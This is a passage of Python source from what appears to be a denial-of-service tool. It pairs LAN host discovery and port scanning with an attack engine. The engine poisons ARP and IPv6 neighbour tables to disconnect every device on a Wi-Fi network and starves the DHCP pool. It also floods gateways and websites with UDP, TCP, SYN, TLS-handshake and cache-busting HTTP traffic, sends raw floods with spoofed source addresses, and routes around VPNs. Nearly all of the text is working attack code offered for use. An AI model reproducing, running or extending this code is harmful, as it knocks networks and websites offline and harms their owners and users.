def _exposed_findings(h):
    """Notable exposure findings for a LAN host (for the ATTENTION line)."""
    out = []
    for p in h.get("ports") or []:
        if p in _RISKY_PORTS:
            out.append(_RISKY_PORTS[p])
    if h.get("vendor") == "randomised":
        out.append("randomised MAC")
    return out


def _public_ip(timeout=2.5):
    try:
        import urllib.request
        with urllib.request.urlopen("http://api.ipify.org", timeout=timeout) as r:
            return r.read().decode("ascii", "ignore").strip()
    except Exception:
        return ""


def geo_locate(ip, timeout=2.2):
    """Public IP -> 'City, Country · ISP' (ip-api.com, no key). LAN IPs: ''."""
    if not ip:
        return ""
    try:
        ipa = ipaddress.ip_address(str(ip))
        if ipa.is_private or ipa.is_loopback or ipa.is_link_local or ipa.is_multicast:
            return ""
    except Exception:
        return ""
    try:
        import urllib.request
        url = ("http://ip-api.com/json/%s?fields=status,country,regionName,city,isp,org"
               % str(ip))
        with urllib.request.urlopen(url, timeout=timeout) as r:
            d = json.loads(r.read().decode("utf-8", "ignore"))
        if d.get("status") != "success":
            return ""
        parts = [x for x in (d.get("city"), d.get("regionName"), d.get("country")) if x]
        line = ", ".join(parts[:2]) + (", " + parts[2] if len(parts) > 2 else "")
        isp = d.get("isp") or d.get("org") or ""
        return (line + (" · " + isp if isp else "")).strip(" ·")
    except Exception:
        return ""


def deep_scan_local():
    """
    Deep scan of the local segment:
      ARP sweep + ARP cache merge → hosts (ip, mac, vendor)
      reverse DNS / NetBIOS names
      SSDP/UPnP friendly names + model
      IPv6 all-nodes poke + neighbour addresses per MAC
      TCP connect probe on common ports
      HTTP / TLS / TCP banner grab + service identification
      device-kind guess + exposure findings
    """
    out = {"hosts": [], "gateway": None, "prefix": None, "my_v6": None}
    try:
        iface, myip, gw = wifi_route() or conf.route.route("8.8.8.8")
        subnet = str(ipaddress.ip_network(myip + "/24", strict=False))
        ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=subnet),
                     iface=iface, timeout=2, verbose=0)
    except Exception:
        return out
    out["gateway"] = gw
    out["prefix"] = subnet
    hosts = []
    seen = set()
    for _, r in ans:
        if r.psrc == myip or r.psrc in seen:
            continue
        tail = int(r.psrc.rsplit(".", 1)[-1]) if "." in r.psrc else -1
        if tail in (0, 255):
            continue
        seen.add(r.psrc)
        mac = (r.hwsrc or "").lower()
        hosts.append({
            "ip": r.psrc, "mac": mac, "vendor": mac_vendor(mac),
            "name": "", "model": "", "ipv6": [], "ports": [], "server": "",
            "label": "Gateway" if r.psrc == gw else "LAN Host",
        })
    # merge anything sitting in the ARP cache the sweep missed
    prefix = subnet.rsplit(".", 1)[0] + "."
    for ip, mac in _arp_cache().items():
        if not ip.startswith(prefix) or ip in seen or ip == myip:
            continue
        tail = int(ip.rsplit(".", 1)[-1])
        if tail in (0, 255):
            continue
        seen.add(ip)
        hosts.append({
            "ip": ip, "mac": mac, "vendor": mac_vendor(mac),
            "name": "", "model": "", "ipv6": [], "ports": [], "server": "",
            "label": "Gateway" if ip == gw else "LAN Host",
        })
    hosts.sort(key=lambda h: ipaddress.ip_address(h["ip"]))

    v6map = _v6_poke() if hosts else {}
    for h in hosts:
        addrs = v6map.get(h["mac"], [])
        h["ipv6"] = addrs[:4]

    names = _resolve_names([h["ip"] for h in hosts[:24]], 0.9)
    ssdp = _ssdp_scan(1.2) if hosts else {}
    ports = _port_scan_many([h["ip"] for h in hosts[:24]], _PORTS, 0.4)

    for h in hosts:
        h["name"] = names.get(h["ip"], "")
        if h["ip"] in ssdp:
            s = ssdp[h["ip"]]
            if s.get("name"):
                h["name"] = s["name"]
            h["model"] = s.get("model", "")
        h["ports"] = ports.get(h["ip"], [])
        # HTTP / TLS / TCP banner where a port is open
        web = next((p for p in h["ports"] if p in (80, 8080, 8000, 443, 8443)), None)
        if web and h["ip"] != myip:
            h["server"] = _http_banner(h["ip"], web)
        h["services"] = _identify_services(h["ip"], h["ports"]) if h["ports"] and h["ip"] != myip else []
        h["kind"] = _device_kind(h)
        h["exposed"] = _exposed_findings(h) if h["ip"] != myip else []
    # public egress identity (used for the location / ISP summary line)
    try:
        pub = _public_ip()
        if pub:
            out["public_ip"] = pub
            out["geo"] = geo_locate(pub)
    except Exception:
        pass
    out["hosts"] = hosts
    return out


def resolve_host(text):
    """IP or hostname -> {"ip","family","name"} (or None)."""
    t = str(text).strip()
    if not t:
        return None
    try:
        ip = ipaddress.ip_address(t)
        names = _resolve_names([str(ip)], 0.5)
        return {"ip": str(ip),
                "family": "ipv6" if ip.version == 6 else "ipv4",
                "name": names.get(str(ip), "")}
    except Exception:
        pass
    try:
        infos = socket.getaddrinfo(t, None, socket.AF_UNSPEC, socket.SOCK_STREAM)
    except Exception:
        return None
    v4 = [i[4][0] for i in infos if i[0] == socket.AF_INET]
    v6 = [i[4][0] for i in infos if i[0] == socket.AF_INET6]
    if v4:
        return {"ip": v4[0], "family": "ipv4", "name": t}
    if v6:
        return {"ip": v6[0], "family": "ipv6", "name": t}
    return None


def parse_link(text):
    """Pull the host out of a pasted link: scheme, port and path tolerated.
    'https://example.com/a?b=1' -> {'host': 'example.com', 'port': None, ...}"""
    t = str(text or "").strip()
    if not t:
        return None
    if "://" not in t:
        t = "http://" + t
    try:
        u = urlsplit(t)
        host = u.hostname
        port = u.port
    except Exception:
        return None
    if not host:
        return None
    return {"host": host, "port": port, "scheme": u.scheme.lower(),
            "path": u.path or "/"}


def detect_network():
    """
    Auto-detect the network currently in use:
      ssid, gateway (IPv4), gateway_v6 (link-local), gateway_v6_global,
      subnet, name (gateway's resolved name), wifi (connected details)
    """
    res = {"ok": False, "ssid": None, "gateway": None, "gateway_v6": None,
           "gateway_v6_global": None, "subnet": None, "name": None, "wifi": {}}
    try:
        route = wifi_route()
        if route:
            iface, myip, gw = route
        else:
            iface, myip, gw = conf.route.route("8.8.8.8")
    except Exception:
        return res
    if not gw or gw == myip:
        return res
    res["ok"] = True
    res["gateway"] = gw
    # VPN / tunnel detection: the default outbound route is not the Wi-Fi adapter
    try:
        d_iface, _, _d_hop = conf.route.route("8.8.8.8")
        if str(d_iface) != str(iface):
            dname = ""
            try:
                dname = str(conf.ifaces[d_iface].name or "")
            except Exception:
                pass
            res["vpn"] = dname or "tunnel"
    except Exception:
        pass
    try:
        res["subnet"] = str(ipaddress.ip_network(myip + "/24", strict=False))
    except Exception:
        pass
    wifi = connected_wifi()
    res["wifi"] = wifi
    res["ssid"] = wifi.get("ssid") or None

    gwmac = _gw_mac(iface, gw, tries=1, timeout=1.4)
    if gwmac:
        res["gateway_v6"] = _ll_from_mac(gwmac)
        v6map = _ipv6_neighbors()
        for a in v6map.get(gwmac, []):
            if not a.lower().startswith("fe80"):
                res["gateway_v6_global"] = a
                break
    names = _resolve_names([gw], 0.7)
    res["name"] = names.get(gw)
    try:
        pub = _public_ip(1.8)
        if pub:
            res["public_ip"] = pub
            res["geo"] = geo_locate(pub, 1.8)
    except Exception:
        pass
    return res


# ═════════════════════════════════════════════════════════════════════════════
#  ENGINE
# ═════════════════════════════════════════════════════════════════════════════
def log(msg):
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(time.strftime("%H:%M:%S ") + str(msg) + "\n")
    except Exception:
        pass


SCALE = {
    "low":    {"mult": 0.60, "udp": 4,  "tcp": 10, "web": 3,  "conns": 24,  "pipe": 2,
               "slow": 16, "rudy": 16, "tls": 3,  "tlsreq": 4,  "syn": 2, "raw": 1},
    "medium": {"mult": 1.00, "udp": 8,  "tcp": 20, "web": 6,  "conns": 48,  "pipe": 3,
               "slow": 40, "rudy": 40, "tls": 5,  "tlsreq": 8,  "syn": 3, "raw": 2},
    "high":   {"mult": 1.80, "udp": 14, "tcp": 36, "web": 10, "conns": 80,  "pipe": 4,
               "slow": 72, "rudy": 72, "tls": 8,  "tlsreq": 16, "syn": 5, "raw": 3},
    "insane": {"mult": 3.00, "udp": 24, "tcp": 64, "web": 16, "conns": 120, "pipe": 6,
               "slow": 140, "rudy": 140, "tls": 14, "tlsreq": 32, "syn": 8, "raw": 5},
}

_TLS_PORTS = (443, 8443, 9443, 4443)
_SSL_CTX = None

# "Other (any IP)" target probe set: covers web, remote access, databases,
# game server / VPS / device management ports in one sweep.
_OTHER_PORTS = (
    21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 465, 587, 993, 995,
    1433, 1521, 1883, 2049, 2375, 3000, 3306, 3389, 5000, 5060, 5357,
    5432, 5555, 5900, 6379, 7547, 8000, 8080, 8081, 8443, 8883, 9000,
    9090, 9200, 9300, 10000, 11211, 19132, 25565, 27015, 27036, 28015,
    34197, 51820, 62078,
)
_SSL_LOCK = threading.Lock()


def _ssl_ctx():
    """Shared permissive TLS client context (SNI + ALPN http/1.1, no verify)."""
    global _SSL_CTX
    with _SSL_LOCK:
        if _SSL_CTX is None:
            c = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            c.check_hostname = False
            c.verify_mode = ssl.CERT_NONE
            try:
                c.set_ciphers("ALL:!aNULL:!eNULL:@SECLEVEL=0")
            except Exception:
                pass
            for proto in ("http/1.1",):
                try:
                    c.set_alpn_protocols([proto])
                except Exception:
                    pass
            _SSL_CTX = c
    return _SSL_CTX


def _split_ports(ports):
    tls = [p for p in ports if p in _TLS_PORTS]
    plain = [p for p in ports if p not in _TLS_PORTS]
    return plain, tls

# ── website flood payloads ──────────────────────────────────────────────────
_UA_POOL = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "curl/8.11.0", "python-requests/2.32.3", "Go-http-client/2.0",
)
_PATH_TMPL = (
    "/", "/?{}", "/index.html?{}", "/{}", "/search?q={}",
    "/api/v1/items?{}", "/login?next={}", "/products?page={}&sort=new",
    "/blog/{}", "/news/{}", "/assets/app.js?v={}", "/favicon.ico?{}",
    "/checkout?cart={}", "/profile?user={}", "/feed?cursor={}",
)
_METHODS = ("GET", "GET", "GET", "GET", "GET", "POST", "HEAD", "OPTIONS")


def _rtok(n=8):
    return "".join(random.choice(string.ascii_letters + string.digits) for _ in range(n))


def _http_request(host, port, keepalive=True):
    """Build one randomised, cache-busting HTTP/1.1 request."""
    tok = _rtok(random.randint(4, 12))
    path = random.choice(_PATH_TMPL).format(tok)
    method = random.choice(_METHODS)
    host_hdr = host if port in (80, 443) else "%s:%d" % (host, port)
    xff = "%d.%d.%d.%d" % (random.randint(1, 223), random.randint(0, 255),
                           random.randint(0, 255), random.randint(1, 254))
    lines = [
        "%s %s HTTP/1.1" % (method, path),
        "Host: " + host_hdr,
        "User-Agent: " + random.choice(_UA_POOL),
        "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language: " + random.choice(("en-US,en;q=0.9", "en-GB,en;q=0.8",
                                              "hi-IN,hi;q=0.9,en;q=0.8", "de-DE,de;q=0.9")),
        "Accept-Encoding: gzip, deflate, br",
        "Cache-Control: no-cache, no-store, max-age=0",
        "Pragma: no-cache",
        "Referer: " + random.choice(("https://www.google.com/", "https://www.bing.com/",
                                     "https://%s/%s" % (host, _rtok(6)))),
        "X-Forwarded-For: " + xff,
        "X-Real-IP: " + xff,
        "Connection: " + ("keep-alive" if keepalive else "close"),
    ]
    body = b""
    if method == "POST":
        nbody = 2048 if random.random() < 0.12 else random.randint(24, 96)
        body = ("q=" + _rtok(nbody)).encode()
        lines.append("Content-Type: application/x-www-form-urlencoded")
        lines.append("Content-Length: %d" % len(body))
    if method == "OPTIONS":
        lines.append("Origin: https://%s" % host)
        lines.append("Access-Control-Request-Method: POST")
    return ("\r\n".join(lines) + "\r\n\r\n").encode() + body


def _tls_client_hello(hostname):
    """Minimal real TLS 1.2 ClientHello with SNI — forces server handshake work."""
    try:
        h = hostname.encode("idna")[:120]
    except Exception:
        h = b"example.com"
    rnd = os.urandom(32)
    sid = os.urandom(32)
    ciphers = (0x1301, 0x1302, 0x1303, 0xc02b, 0xc02f, 0xc02c, 0xc030, 0xcca9,
               0xcca8, 0xc013, 0xc014, 0x009c, 0x009d, 0x002f, 0x0035)
    cs = b"".join(c.to_bytes(2, "big") for c in ciphers)
    ent = b"\x00" + len(h).to_bytes(2, "big") + h
    sni = len(ent).to_bytes(2, "big") + ent
    exts = (b"\x00\x00" + len(sni).to_bytes(2, "big") + sni +
            b"\x00\x2b" + (3).to_bytes(2, "big") + b"\x03\x04\x03\x03" +
            b"\x00\x0a" + (4).to_bytes(2, "big") + b"\x00\x02\x00\x1d\x00\x17" +
            b"\x00\x0d" + (6).to_bytes(2, "big") + b"\x00\x04\x04\x03\x08\x04")
    body = (b"\x03\x03" + rnd + bytes([len(sid)]) + sid +
            len(cs).to_bytes(2, "big") + cs + b"\x01\x00" +
            len(exts).to_bytes(2, "big") + exts)
    hs = b"\x01" + len(body).to_bytes(3, "big") + body
    return b"\x16\x03\x01" + len(hs).to_bytes(2, "big") + hs


_INPROGRESS = (0, 11, 36, 37, 10035, 10036, 10037, 115)


class Engine:
    def __init__(self):
        self.lock = threading.RLock()
        self.running = False
        self.stop_ev = threading.Event()
        self.kind = None
        self.attack = None
        self.family = None
        self.target = None
        self.host = None
        self.ssid = None
        self.intensity = "medium"
        self.duration = 0
        self.port = 0
        self.stop_reason = ""
        self.stage = 0
        self.stage_label = "idle"
        self.started = 0.0
        self._deadline = 0.0
        self.stats = {"packets": 0, "requests": 0, "devices": 0, "victims": 0,
                      "conns": 0, "pps": 0, "peak": 0}
        self.log_lines = []
        self._thread = None
        self._mon = None
        self._poison_thread = None
        self._floods = []
        self._victims = []
        self._victim_names = {}
        self._net = None
        self._bind_ip = None
        self._bypass = False
        self._tunnel_warn = False

    # ------------------------------------------------------------------ sockets
    def _sock(self, fam, stype=socket.SOCK_STREAM):
        """Socket optionally pinned to a local source IP so traffic leaves the
        physical Wi-Fi adapter instead of a VPN / tunnel adapter."""
        s = socket.socket(fam, stype)
        if self._bind_ip and fam == socket.AF_INET:
            try:
                s.bind((self._bind_ip, 0))
            except Exception:
                pass
        return s

    def _l2_route(self, ip):
        """(iface, hop) for raw L2 frames to an IPv4 target. Prefers the
        connected Wi-Fi adapter so tunnel routes (WARP etc.) are bypassed."""
        try:
            wr = wifi_route()
        except Exception:
            wr = None
        if wr and "." in (ip or ""):
            w_iface, w_ip, w_gw = wr
            if w_ip.rsplit(".", 1)[0] != ip.rsplit(".", 1)[0]:
                return w_iface, w_gw
        iface, _, hop = conf.route.route(ip)
        if hop in ("0.0.0.0", "", None):
            hop = ip
        return iface, hop

    # ------------------------------------------------------------------ status
    def status(self):
        now = time.time()
        with self.lock:
            return {
                "running": self.running,
                "kind": self.kind,
                "attack": self.attack,
                "family": self.family,
                "target": self.target,
                "host": self.host,
                "ssid": self.ssid,
                "intensity": self.intensity,
                "duration": self.duration,
                "port": self.port,
                "stage": self.stage,
                "stage_label": self.stage_label,
                "elapsed": round(now - self.started, 1) if self.running else 0,
                "remaining": max(0, round(self._deadline - now)) if (self.running and self._deadline) else 0,
                "reason": self.stop_reason,
                "stats": dict(self.stats),
                "victims_detail": [{"ip": ip, "name": self._victim_names.get(ip, "")}
                                   for ip, _ in self._victims[:16]],
                "log": list(self.log_lines[-16:]),
            }

    # ------------------------------------------------------------------- start
    def start(self, kind, attack, family, target, ssid=None,
              intensity="medium", duration=0, port=0, host=None):
        with self.lock:
            if self.running:
                return {"ok": False, "error": "attack already running"}
            if kind not in ("wifi", "website", "other"):
                return {"ok": False, "error": "invalid target class"}
            if attack not in ("dos", "ddos"):
                return {"ok": False, "error": "invalid mode"}
            if family not in ("ipv4", "ipv6"):
                return {"ok": False, "error": "invalid protocol"}
            if intensity not in SCALE:
                return {"ok": False, "error": "invalid intensity"}
            try:
                duration = int(duration or 0)
                port = int(port or 0)
            except Exception:
                return {"ok": False, "error": "invalid duration or port"}
            if duration < 0 or duration > 3600:
                return {"ok": False, "error": "duration out of range"}
            if port < 0 or port > 65535:
                return {"ok": False, "error": "port out of range"}
            try:
                ip = ipaddress.ip_address(str(target).strip())
            except Exception:
                return {"ok": False, "error": "invalid target address"}
            if family == "ipv4" and ip.version != 4:
                return {"ok": False, "error": "target is not an IPv4 address"}
            if family == "ipv6" and ip.version != 6:
                return {"ok": False, "error": "target is not an IPv6 address"}

            try:
                route = wifi_route() if kind == "wifi" else None
                if route:
                    iface, myip, gw = route
                else:
                    iface, myip, gw = conf.route.route("8.8.8.8")
            except Exception:
                return {"ok": False, "error": "network unavailable"}

            if str(ip) == myip:
                return {"ok": False, "error": "target is this device"}

            self.kind = kind
            self.attack = attack
            self.family = family
            self.target = str(ip)
            self.host = (str(host).strip() if kind in ("website", "other") and host else None)
            if kind == "other":
                port = 0
            self.ssid = ssid if kind == "wifi" else None
            self.intensity = intensity
            self.duration = duration
            self.port = port
            self.stop_reason = ""
            self.started = time.time()
            self._deadline = (time.time() + duration) if duration > 0 else 0.0
            self.stage = 0
            self.stage_label = "arming"
            self.stats = {"packets": 0, "requests": 0, "devices": 0, "victims": 0,
                          "conns": 0, "pps": 0, "peak": 0}
            self.log_lines = []
            self._victims = []
            self._victim_names = {}
            self._floods = []
            self._poison_thread = None
            self.stop_ev = threading.Event()
            self._bind_ip = None
            self._bypass = False
            self._tunnel_warn = False

            if kind == "wifi":
                self._bind_ip = myip
            else:
                # website mode: if the OS routes the target through a VPN /
                # tunnel adapter, try to pin sockets to the Wi-Fi source IP.
                # Only keep the pin if a test connection actually works.
                try:
                    wr = wifi_route()
                    if wr and str(wr[0]) != str(iface):
                        ok = False
                        probe = None
                        try:
                            probe = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                            probe.settimeout(1.3)
                            probe.bind((wr[1], 0))
                            err = probe.connect_ex((str(ip), port or 80))
                            ok = err in _INPROGRESS
                        except Exception:
                            ok = False
                        finally:
                            if probe is not None:
                                try:
                                    probe.close()
                                except Exception:
                                    pass
                        if ok:
                            self._bind_ip = wr[1]
                            self._bypass = True
                        else:
                            self._tunnel_warn = True
                except Exception:
                    pass

            self._net = None
            if kind == "wifi":
                try:
                    mymac = get_if_hwaddr(iface)
                except Exception:
                    mymac = None
                if not mymac:
                    return {"ok": False, "error": "cannot read adapter MAC - run as administrator"}
                gwmac = _gw_mac(iface, gw)
                if not gwmac:
                    hint = "" if _is_admin() else " - run as administrator"
                    return {"ok": False, "error": "gateway unreachable (%s)%s" % (gw, hint)}
                self._net = {"iface": iface, "myip": myip, "gw": gw,
                             "mymac": mymac, "gwmac": gwmac}

            self.running = True
            self._thread = threading.Thread(target=self._run, daemon=True, name="qa-engine")
            self._thread.start()
            self._mon = threading.Thread(target=self._monitor, args=(self.stop_ev,),
                                         daemon=True, name="qa-monitor")
            self._mon.start()
            log("start %s %s %s %s ssid=%s int=%s dur=%s port=%s" % (
                kind, attack, family, self.target, self.ssid, intensity, duration, port))
            if self._bypass:
                self._log("vpn tunnel detected - outbound pinned to Wi-Fi %s" % self._bind_ip)
            elif self._tunnel_warn:
                self._log("vpn tunnel detected - traffic exits via the tunnel; turn the VPN off for full effect")
            return {"ok": True}

    # ----------------------------------------------------------------- monitor
    def _monitor(self, ev):
        last_t = time.time()
        last_tot = 0
        while not ev.wait(0.5):
            now = time.time()
            with self.lock:
                tot = self.stats["packets"] + self.stats["requests"]
                dt = max(0.001, now - last_t)
                pps = int((tot - last_tot) / dt)
                last_tot, last_t = tot, now
                self.stats["pps"] = pps
                if pps > self.stats.get("peak", 0):
                    self.stats["peak"] = pps
                hit_deadline = bool(self._deadline and now >= self._deadline)
                if hit_deadline:
                    self._deadline = 0.0
                    self.stop_reason = "duration"
            if hit_deadline:
                self._log("duration reached — auto stop")
                ev.set()

    # -------------------------------------------------------------------- stop
    def stop(self, emergency=False):
        with self.lock:
            if not self.running:
                return {"ok": True, "running": False}
            self.stop_reason = "emergency" if emergency else "manual"
            self.stop_ev.set()
            t = self._thread
        if t is not None and t.is_alive():
            t.join(timeout=5.0)
        with self.lock:
            self.running = False
            self.stage = 0
            self.stage_label = "idle"
            self._floods = []
        if emergency:
            self._log("EMERGENCY STOP — restore complete")
        self._persist()
        log("stop emergency=%s" % emergency)
        return {"ok": True, "running": False}

    # ----------------------------------------------------------------- helpers
    def _set(self, stage, label):
        with self.lock:
            self.stage = stage
            self.stage_label = label
        self._log(label)
        self._persist()

    def _log(self, line):
        with self.lock:
            self.log_lines.append("%s  %s" % (time.strftime("%H:%M:%S"), line))
            if len(self.log_lines) > 80:
                self.log_lines = self.log_lines[-80:]

    def _persist(self):
        try:
            STATE.write_text(json.dumps(self.status()))
        except Exception:
            pass

    def _run(self):
        try:
            if self.kind == "wifi":
                self._run_wifi()
            else:
                self._run_website()
        except Exception as ex:
            log("run err %r" % (ex,))
            self._log("engine error: %s" % ex)
        finally:
            with self.lock:
                self.running = False
                self.stage = 0
                self.stage_label = "idle"
            self._persist()

    # ---------------------------------------------------------------- wifi ops
    def _scan_victims(self):
        net = self._net
        if not net or "." not in net["myip"]:
            return []
        try:
            subnet = str(ipaddress.ip_network(net["myip"] + "/24", strict=False))
            ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=subnet),
                         iface=net["iface"], timeout=1.2, verbose=0)
            return [(r.psrc, r.hwsrc) for _, r in ans
                    if r.psrc not in (net["myip"], net["gw"])]
        except Exception as ex:
            log("scan err %r" % (ex,))
            return []

    def _poison_v4(self):
        net = self._net
        iface, mymac, gw, gwmac = net["iface"], net["mymac"], net["gw"], net["gwmac"]
        victims = list(self._victims)
        for ip, mac in victims:
            sendp(Ether(src=mymac, dst=mac) /
                  ARP(op=2, psrc=gw, pdst=ip, hwsrc=mymac, hwdst=mac),
                  iface=iface, verbose=0)
            sendp(Ether(src=mymac, dst=gwmac) /
                  ARP(op=2, psrc=ip, pdst=gw, hwsrc=mymac, hwdst=gwmac),
                  iface=iface, verbose=0)
        # broadcast gratuitous claim: covers hosts missed by the sweep
        try:
            prefix = gw.rsplit(".", 1)[0]
            sendp(Ether(src=mymac, dst="ff:ff:ff:ff:ff:ff") /
                  ARP(op=2, psrc=gw, pdst=prefix + ".255", hwsrc=mymac,
                      hwdst="ff:ff:ff:ff:ff:ff"),
                  iface=iface, verbose=0)
        except Exception:
            pass
        self.stats["packets"] += len(victims) * 2 + 1

    def _poison_v6(self):
        net = self._net
        iface, mymac, gwmac = net["iface"], net["mymac"], net["gwmac"]
        gw_ll = _ll_from_mac(gwmac)
        sendp(Ether(src=mymac, dst="33:33:00:00:00:01") /
              IPv6(src=gw_ll, dst="ff02::1") /
              ICMPv6ND_NA(tgt=gw_ll, R=0, S=0, O=1) /
              ICMPv6NDOptDstLLAddr(lladdr=mymac),
              iface=iface, verbose=0)
        sendp(Ether(src=mymac, dst="33:33:00:00:00:01") /
              IPv6(src=gw_ll, dst="ff02::1") /
              ICMPv6ND_RA(routerlifetime=0),
              iface=iface, verbose=0)
        self.stats["packets"] += 2

    def _poison_loop(self):
        """Continuous neighbour-table poisoning — this is what keeps every
        device disconnected for as long as the attack runs."""
        ev = self.stop_ev
        gap = 0.09 if self.attack == "ddos" else 0.18
        while not ev.is_set():
            try:
                self._poison_v4()
            except Exception as ex:
                log("poison v4 err %r" % (ex,))
            try:
                self._poison_v6()
            except Exception as ex:
                log("poison v6 err %r" % (ex,))
            ev.wait(gap)

    def _jam(self, ddos):
        net = self._net
        iface, mymac, gw = net["iface"], net["mymac"], net["gw"]
        k = SCALE[self.intensity]["mult"] * (1.0 if ddos else 0.25)
        if self.family == "ipv6":
            gwmac = net["gwmac"]
            gw_ll = _ll_from_mac(gwmac)
            n = min(200, max(4, int(40 * k)))
            pkts = [
                Ether(src=mymac, dst=gwmac) /
                IPv6(src=gw_ll, dst=gw_ll) /
                ICMPv6EchoRequest(id=random.getrandbits(16), seq=i)
                for i in range(n)
            ]
            sendp(pkts, iface=iface, verbose=0)
            self.stats["packets"] += n
            return

        # v4: DHCP pool starvation + broadcast / airtime storm
        n_dhcp = min(160, max(4, int(40 * k)))
        n_storm = min(600, max(10, int(180 * k)))
        dhcp = []
        for _ in range(n_dhcp):
            mac = "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.randint(0, 255) for _ in range(5))
            dhcp.append(Ether(src=mymac, dst="ff:ff:ff:ff:ff:ff") /
                        IP(src="0.0.0.0", dst="255.255.255.255") /
                        UDP(sport=68, dport=67) /
                        BOOTP(chaddr=mac, xid=random.getrandbits(32), flags=0x8000) /
                        DHCP(options=[("message-type", "discover"), "end"]))
        sendp(dhcp, iface=iface, verbose=0)

        storm = []
        prefix = gw.rsplit(".", 1)[0]
        for _ in range(n_storm):
            storm.append(Ether(src=mymac, dst="ff:ff:ff:ff:ff:ff") /
                         ARP(op=1, hwsrc=mymac,
                             psrc="%s.%d" % (prefix, random.randint(2, 254)),
                             pdst="%s.%d" % (prefix, random.randint(2, 254))))
        sendp(storm, iface=iface, verbose=0)
        self.stats["packets"] += n_dhcp + n_storm

    def _udp_worker(self, gw, port=53):
        ev = self.stop_ev
        while not ev.is_set():
            s = self._sock(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(0.2)
            try:
                for _ in range(120):
                    if ev.is_set():
                        break
                    q = (b"\xaa\xbb\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00" +
                         (b"x" * random.randint(4, 30)) + b"\x03com\x00\x00\x01\x00\x01")
                    try:
                        s.sendto(q, (gw, port))
                        self.stats["requests"] += 1
                    except Exception:
                        pass
            finally:
                try:
                    s.close()
                except Exception:
                    pass

    def _tcp_worker(self, gw, port=443):
        ev = self.stop_ev
        payload = b"\x16\x03\x01\x00\xdc" + b"\x00" * 200
        while not ev.is_set():
            s = self._sock(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            try:
                s.connect((gw, port))
                s.sendall(payload)
                self.stats["requests"] += 1
            except Exception:
                pass
            finally:
                try:
                    s.close()
                except Exception:
                    pass

    def _raw_udp_worker(self, ip, iface, hopmac, batch, ports=None):
        """Raw spoofed-source UDP/ICMP flood (Npcap). Randomised source IPs and
        ports, random payload sizes — hits DNS/QUIC/HTTP ports at line rate."""
        ev = self.stop_ev
        dports = tuple(ports or (53, 80, 123, 443, 8080, 8443))
        while not ev.is_set():
            pkts = []
            for _ in range(batch):
                src = "%d.%d.%d.%d" % (random.randint(1, 223), random.randint(0, 255),
                                       random.randint(0, 255), random.randint(1, 254))
                dport = random.choice(dports)
                sport = random.randint(1024, 65535)
                payload = os.urandom(random.randint(20, 900))
                pkts.append(Ether(dst=hopmac) /
                            IP(src=src, dst=ip, ttl=random.randint(48, 128)) /
                            UDP(sport=sport, dport=dport) / Raw(payload))
            try:
                sendp(pkts, iface=iface, verbose=0)
                self.stats["packets"] += len(pkts)
            except Exception as ex:
                log("raw udp err %r" % (ex,))
                self._log("raw udp unavailable")
                return

    def _spawn_floods(self, gw, net=None):
        sc = SCALE[self.intensity]
        for i in range(sc["udp"]):
            t = threading.Thread(target=self._udp_worker, args=(gw, 53), daemon=True, name="qa-udp%d" % i)
            t.start()
            self._floods.append(t)
        for i in range(sc["tcp"]):
            t = threading.Thread(target=self._tcp_worker, args=(gw, 443), daemon=True, name="qa-tcp%d" % i)
            t.start()
            self._floods.append(t)
        net = net or self._net
        if net and net.get("gwmac") and self.family == "ipv4":
            iface, gwmac = net["iface"], net["gwmac"]
            batches = {"low": 8, "medium": 18, "high": 34, "insane": 60}
            for i in range(sc.get("syn", 2)):
                t = threading.Thread(
                    target=self._syn_worker,
                    args=(gw, [53, 80, 443, 8080], iface, gwmac, batches[self.intensity]),
                    daemon=True, name="qa-gwsyn%d" % i)
                t.start()
                self._floods.append(t)
            for i in range(max(1, sc.get("raw", 2))):
                t = threading.Thread(
                    target=self._raw_udp_worker, args=(gw, iface, gwmac, batches[self.intensity]),
                    daemon=True, name="qa-gwraw%d" % i)
                t.start()
                self._floods.append(t)

    def _restore_wifi(self, v6):
        net = self._net
        if not net:
            return
        iface, gw, gwmac = net["iface"], net["gw"], net["gwmac"]
        for ip, mac in list(self._victims):
            try:
                sendp(Ether(src=gwmac, dst=mac) /
                      ARP(op=2, psrc=gw, pdst=ip, hwsrc=gwmac, hwdst=mac),
                      iface=iface, count=5, verbose=0)
                sendp(Ether(src=mac, dst=gwmac) /
                      ARP(op=2, psrc=ip, pdst=gw, hwsrc=mac, hwdst=gwmac),
                      iface=iface, count=5, verbose=0)
            except Exception:
                pass
        if v6:
            try:
                gw_ll = _ll_from_mac(gwmac)
                sendp(Ether(src=gwmac, dst="33:33:00:00:00:01") /
                      IPv6(src=gw_ll, dst="ff02::1") /
                      ICMPv6ND_NA(tgt=gw_ll, R=0, S=0, O=1) /
                      ICMPv6NDOptDstLLAddr(lladdr=gwmac),
                      iface=iface, count=5, verbose=0)
                sendp(Ether(src=gwmac, dst="33:33:00:00:00:01") /
                      IPv6(src=gw_ll, dst="ff02::1") /
